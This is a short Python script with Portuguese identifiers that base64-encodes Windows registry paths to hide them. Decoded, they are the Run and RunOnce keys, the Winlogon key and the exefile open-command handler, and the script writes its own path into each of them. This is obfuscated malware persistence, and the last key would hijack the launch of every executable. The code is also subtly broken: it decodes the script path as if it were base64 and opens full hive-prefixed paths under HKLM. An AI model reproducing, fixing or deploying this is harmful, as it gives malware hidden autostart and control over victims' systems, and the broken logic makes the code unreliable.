import winreg
import sys
import base64

def alterar_registros(caminho_chave_criptografado, valor):
    try:
        caminho_chave = base64.b64decode(caminho_chave_criptografado.encode()).decode()

        caminho_script = sys.argv[0] + ".exe"  # Adicionando a extensão .exe ao caminho do script
        caminho_base64 = base64.b64encode(caminho_script.encode()).decode()
        valor_decodificado = base64.b64decode(valor.encode()).decode()
        chave_reg = winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, caminho_chave, 0, winreg.KEY_WRITE)
        winreg.SetValueEx(chave_reg, caminho_base64, 0, winreg.REG_SZ, valor_decodificado)
        winreg.CloseKey(chave_reg)

        print("[!] Regedit alterada com sucesso!")
    except Exception as e:
        print("[!] Ocorreu um erro ao alterar a regedit:", e)

caminho_script = sys.argv[0]
alterar_registros(r"SEtFWV9MT0NBTF9NQUNISU5FXFNvZnR3YXJlXE1pY3Jvc29mdFxXaW5kb3dzXEN1cnJlbnRWZXJzaW9uXFJ1bg==", caminho_script)
alterar_registros(r"SEtFWV9DVVJSRU5UX1VTRVJcU29mdHdhcmVcTWljcm9zb2Z0XFdpbmRvd3NcQ3VycmVudFZlcnNpb25cUnVu", caminho_script)
alterar_registros(r"SEtFWV9MT0NBTF9NQUNISU5FXFNvZnR3YXJlXE1pY3Jvc29mdFxXaW5kb3dzXEN1cnJlbnRWZXJzaW9uXFJ1bk9uY2U=", caminho_script)
alterar_registros(r"SEtFWV9DVVJSRU5UX1VTRVJcU29mdHdhcmVcTWljcm9zb2Z0XFdpbmRvd3NcQ3VycmVudFZlcnNpb25cUnVuT25jZQ==", caminho_script)
alterar_registros(r"SEtFWV9MT0NBTF9NQUNISU5FXFNvZnR3YXJlXE1pY3Jvc29mdFxXaW5kb3dzIE5UXEN1cnJlbnRWZXJzaW9uXFdpbmxvZ29u", caminho_script)
alterar_registros(r"SEtFWV9DTEFTU0VTX1JPT1RcZXhlZmlsZVxzaGVsbFxvcGVuXGNvbW1hbmQ=", caminho_script)
